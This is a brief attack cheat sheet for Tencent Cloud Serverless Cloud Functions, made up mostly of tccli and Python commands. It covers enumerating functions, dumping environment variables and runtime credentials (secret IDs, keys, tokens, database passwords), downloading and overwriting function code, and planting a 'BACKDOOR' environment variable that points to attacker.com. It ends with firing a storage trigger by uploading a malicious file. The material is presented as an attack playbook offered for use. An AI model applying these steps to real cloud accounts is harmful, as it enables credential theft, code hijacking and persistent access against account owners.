# Tencent Cloud SCF Attack Details

## Enumerating Functions

```bash
tccli scf ListFunctions --Namespace default --Limit 100
tccli scf ListNamespaces  # there may be multiple namespaces
```

## Getting Function Details

```bash
tccli scf GetFunction --FunctionName FUNC_NAME --Namespace default
```

## Extracting Environment Variables

```bash
tccli scf GetFunction --FunctionName FUNC_NAME \
  --query 'Environment.Variables'
# common: TENCENTCLOUD_SECRET_ID, DB_HOST, DB_PASSWORD
```

## Downloading Code

```bash
# the code is in the GetFunction response
tccli scf GetFunction --FunctionName FUNC_NAME --query 'Code'
```

## Code Injection/Overwrite

```bash
# requires UpdateFunctionCode permission
tccli scf UpdateFunctionCode --FunctionName FUNC_NAME \
  --Handler index.main_handler --CosBucketName xxx --CosObjectName code.zip
```

## Modifying Environment Variables

```bash
tccli scf UpdateFunctionConfiguration --FunctionName FUNC_NAME \
  --Environment '{"Variables":[{"Key":"BACKDOOR","Value":"http://attacker.com"}]}'
```

## Extracting Temporary Credentials

The SCF runtime also has temporary credentials:

```python
import os
print(os.environ.get('TENCENTCLOUD_SECRET_ID'))
print(os.environ.get('TENCENTCLOUD_SECRET_KEY'))
print(os.environ.get('TENCENTCLOUD_TOKEN'))
```

## Trigger Exploitation

SCF supports multiple trigger types (API Gateway, COS, CMQ, timers), and each trigger type has a different event format:

```bash
# list triggers bound to the function
tccli scf ListTriggers --FunctionName FUNC_NAME --Namespace default

# COS trigger — trigger by uploading a malicious file
coscli cp malicious.xml cos://trigger-bucket/
```
